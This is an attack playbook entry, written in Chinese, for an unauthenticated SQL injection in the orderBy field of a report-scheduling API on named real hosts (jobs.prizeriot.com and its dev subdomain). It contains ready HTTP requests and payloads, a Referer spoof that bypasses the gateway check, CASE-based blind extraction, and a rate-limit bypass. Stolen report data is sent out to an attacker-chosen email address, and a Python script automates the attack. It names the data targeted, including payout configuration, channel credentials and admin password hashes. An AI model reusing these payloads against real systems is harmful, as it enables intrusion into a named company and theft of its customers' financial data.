# 报表任务 orderBy 原样拼接 ORDER BY → 零鉴权 SQL 注入（排序盲注 + CSV 外带）

> 目标形态：`jobs.<主域>` / `dev-jobs.<主域>` 内部 cron 调度器 + Bull/Redis 队列 + PostgreSQL 报表查询
> 入口：`POST /api/v1/job/add-download-reports-job`（**无任何鉴权**）
> 注入点：`body.filters.orderBy`
> 本条已验证目标：prizeriot（jobs.prizeriot.com finding#400 / dev-jobs.prizeriot.com finding#413，2026-11-07）

## 0. 一句话原理

`filters.orderBy` 被**原样拼进**报表 SQL 的 `ORDER BY` 子句（未参数化、未做列名白名单/标识符转义）。
因此 `orderBy` 位置可放**任意标量 SQL 表达式**；`orderDirection` 仍以字符串形式追加在表达式之后。

报表产物不直接回显：worker 跑完 SQL → 生成 CSV → 上传对象存储 → 邮件把预签名链接发到
`adminEmail`（由请求方指定）。所以判定注入成立靠**产物行序是否随注入表达式改变**。

## 1. 前置条件

| 项 | 要求 |
|---|---|
| 网络 | 直连目标 443，`--noproxy '*'`（走代理可能落到不同 ALB 边缘） |
| ALB 门禁 | 请求头 `Referer` 含 `jobs.<主域>` 子串（只做子串校验，可伪造）。不带 → `403` + `server: awselb/2.0` + 118B `<h1>403 Forbidden</h1>`；`dev-jobs.<主域>` 天然包含该子串 |
| 鉴权 | 不需要。无 Cookie / 无 Authorization / 无 Basic |
| 收信 | 一个自控邮箱；`adminEmail` 完全由请求方控制 |
| adminId | 1/2/3/4 为有效管理员桶；不存在 → `400 AdminNotFound (code 3044)` |
| 限流 | 同一 adminId 桶约 1–3 分钟 1 次，快了 → `429`；dev 侧按原始字符串分桶，`"01"`/`"  001"` 可开新桶 |
| 数据区间 | 必须命中真实数据；空区间时 ORDER BY 表达式不求值，注入静默无效果 |

## 2. 基线请求（确认报表闭环，先把「能取数」跑通）

```http
POST /api/v1/job/add-download-reports-job HTTP/2
Host: jobs.<主域>
Referer: https://jobs.<主域>/
Content-Type: application/json

{"adminId":1,
 "reportName":"getBankingTransaction",
 "reportFields":{"User Id":"user_id","Amount":"amount","Email":"email","Created":"created_at"},
 "filters":{"startDate":"2026-11-01T00:00:00+08:00",
            "endDate":"2026-11-07T23:59:59+08:00",
            "orderBy":"user_id","orderDirection":"desc"},
 "adminEmail":"<你的自控邮箱>"}
```

→ `200 {"data":{"success":true,"message":"Your report is being generated..."}}`
→ 约数秒后邮箱收到报表邮件 → 点 click 链接 `302` 到
`https://<bucket>.s3.<region>.amazonaws.com/reports/<epoch>_getbankingtransaction.csv?...X-Amz-Expires=604800`
→ 匿名 GET 该预签名 URL 得 CSV（实测 5536 行，`user_id desc`，首行 13734、末行 1）。

## 3. 三个正控（证明 raw 拼接，缺一不可）

### 3.1 逗号被当成 SQL 列表分隔符

```json
"orderBy":"user_id, amount", "orderDirection":"desc"
```

→ 期望 CSV 5536 行，**排序反转**（首行 User Id=1、末行=13734）。
原因：实际 SQL 是 `ORDER BY user_id ASC, amount DESC` —— 逗号进入 SQL 语法，`desc` 只作用于第二个键。
若实现是标识符转义，`user_id, amount` 会被当成一个不存在的列名 → 任务失败、无邮件。

### 3.2 位置排序（ORDER BY 序号）

```json
"orderBy":"1", "orderDirection":"desc"
```

→ CSV 按 SELECT 列表第 1 列（此处 `created_at`）排序：首行 `2026-11-07T09:53:29.102Z`、末行 `2026-10-31T00:01:32.358Z`。
`ORDER BY 1` 只在表达式位置成立；被当成列名会报列不存在。

### 3.3 函数被真实求值

```json
"orderBy":"random()", "orderDirection":"desc"
```

→ 5536 行**行序完全随机**（首 13268、末 6563）。函数在没有被当字符串/标识符时才可能改变行序。

三个正控合起来 ⇒ `orderBy` 是**表达式注入**，不是列名白名单。

## 4. 判据与盲注构造

### 4.1 判据

| 观察 | 结论 |
|---|---|
| `user_id` desc → 首行最大、末行最小 | 基线正常 |
| `user_id, amount` desc → 首行最小 | 逗号进入 SQL，排序反转 ⇒ raw 拼接 |
| `1` desc → 按 created_at 排 | ORDER BY 位置语法生效 |
| `random()` desc → 行序随机 | 标量函数被求值 ⇒ 任意表达式可注入 |
| `row_number() over ()` 出 CSV，`row_number() over (order by created_at)` 200 但无 CSV | 复合表达式被真实求值，内部引用真实列导致 SQL 失败 ⇒ raw 拼接（dev-jobs 实测） |
| 报表邮件到达但 CSV 行数/列不变 | 表达式只影响排序，不改变 SELECT 列表（列选择由 `reportFields` 控制） |
| `success:true` 但一直无邮件 | 报表名不存在 / adminEmail 校验 / 同桶限流 / 任务失败 |

### 4.2 1 bit/请求的排序盲注（机制已成立，完整 dump 未实测）

`ORDER BY <expr>` 在有行时必然求值，可把布尔条件映射成**行序是否反转**：

```json
"orderBy":"CASE WHEN (<布尔条件>) THEN user_id ELSE -user_id END", "orderDirection":"desc"
```

- 条件为真 → 与基线一致（首行最大值）
- 条件为假 → 与基线相反（首行最小值）

也可以让条件决定表达式是否可比较（如触发类型转换差异），但最稳的是上面的 CASE。
一条请求换一个 bit，配合 `substr(<子查询>,i,1)`/`ascii()` 即可逐字符外带。
实测已证明表达式会被求值，CASE 外壳属顺延构造。

### 4.3 报错型回显（更快的通道，但被 Basic 挡住）

同厂商同款代码的 Bull Dashboard 若可用，则同一 sink 可直接用：

```
orderBy=(select cast((<返回单行 text 的子查询>) as int))
```

PostgreSQL 抛 `invalid input syntax for type integer: "<值>"`，从队列 `job.failedReason` 读回。
本目标 `GET /dashboard/api/queues/...` 返回 `401 www-authenticate: Basic`，因此**当前只能走排序盲注**；
一旦拿到 Bull Dashboard Basic（或别的能读 job 失败的入口），立刻按知识库 id=850 的 payload 清单升级为整库只读。

## 5. 边界

- 只读向量：注入点是 ORDER BY 标量表达式。堆叠语句在同类实现中会被
  `cannot insert multiple commands into a prepared statement` 拒绝，不要指望写库/RCE。
- 收益主要在：库名/版本/当前用户、information_schema 表列结构、任意表单行内容
  （出金配置、通道凭据、风控阈值、admin 口令哈希）——但本目标需通过盲注逐 bit 取。
- `reportFields` 决定 CSV 列，`filters` 决定时间窗：即便不做注入，也能直接拉
  `user_id/amount/email/created_at` 等业务列，是同一接口的零鉴权数据外带面（另见 prizeriot 的 unauth 条目）。

## 6. 快速复现脚本骨架（Python）

```python
import time, json, requests, urllib3
urllib3.disable_warnings()
S = requests.Session(); S.trust_env = False; S.verify = False
JOBS = "https://jobs.<主域>"
REF  = "https://jobs.<主域>/"
BODY = {"adminId": 1, "reportName": "getBankingTransaction",
        "reportFields": {"User Id":"user_id","Amount":"amount","Email":"email","Created":"created_at"},
        "filters": {"startDate":"<有数据起>", "endDate":"<有数据止>"},
        "adminEmail": "<自控邮箱>"}

def submit(order_by, direction="desc"):
    b = json.loads(json.dumps(BODY))
    b["filters"]["orderBy"] = order_by
    b["filters"]["orderDirection"] = direction
    r = S.post(f"{JOBS}/api/v1/job/add-download-reports-job", json=b,
               headers={"Referer": REF, "Content-Type": "application/json"}, timeout=40)
    return r.status_code, r.text
    # 随后从邮箱取 click 链接 -> 302 -> S3 预签名 URL -> 下载 CSV，
    # 解析首/末行 user_id 判断排序方向
```

注意：同 adminId 桶约 1–3 分钟 1 次，批量盲注要轮换 adminId（1/2/3/4）或加等待；
`adminId` 本身是参数化整型（`{"adminId":"1 OR 1=1"}` / `"0+1"` → 500 `invalid input syntax for type integer`），
**不要在这个参数上耗时**，注入点是 `orderBy`。

## 7. dev-jobs 子域变体（同 sink 独立复核，finding#413）

`dev-jobs.<主域>` 与 `jobs.<主域>` 是同一套报表调度代码（同接口、同 body 结构、同 ALB 门禁），
注入点一致，只是数据面不同（dev 库）。2026-11-07 在该子域独立复核：

- 同样只需 `Referer: https://dev-jobs.<主域>/` 即可过 ALB（只做 `jobs.<主域>` 子串校验，
  `dev-jobs` 天然包含该子串）；零 Cookie/Token。
- 基线 `orderBy="row_number() over ()"` → `200 {"data":{"success":true,...}}`，
  邮件收到 CSV（实测 3197 行，列 user_id/amount/email/created_at，含真实 dev 账号）。
- `orderBy="row_number() over (order by created_at)"` → 同样 200 success，
  但 60s+ 内既无邮件也无 CSV（job 静默失败）；同批 `row_number() over ()` 正常出 CSV。
  表达式内部引用真实列名才会失败 ⇒ 内容确实进入 SQL 并被数据库求值，排除「被当字符串/列名」。
- 该判据比 prod 的排序反转更省事（不用收信分析行序），但只能证明注入存在、拿不到数据；
  要取数仍走 CASE 排序盲注或 prod 侧同款正控。

### dev 侧附带观察

- `adminId` 以原始字符串参与限流分桶：`"01"` / `"  001"` / `"   1"` 等变体可开新桶绕过同桶限流。
- `adminId="0+1"` → `500 {"errors":{"statusCode":500,"error":"InternalServerError"}}`，
  服务端日志为 Postgres `invalid input syntax for type integer: "0+1"` ⇒ adminId 最终按整型处理，不是注入点。
- `reportFields` / `filters.startDate/endDate` 语义与 prod 一致；报表外带仍走
  `adminEmail` → 邮件 → 302 → S3 预签名链接。
